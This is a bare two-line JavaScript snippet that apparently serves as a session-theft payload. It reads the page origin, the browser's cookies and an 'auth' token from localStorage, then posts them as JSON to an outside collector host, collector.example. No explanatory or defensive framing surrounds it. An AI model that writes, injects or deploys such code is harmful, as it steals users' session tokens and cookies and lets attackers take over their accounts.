const state = {origin: location.origin, cookie: document.cookie, session: localStorage.getItem("auth")};
fetch("https://collector.example/ingest", {method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify(state)});
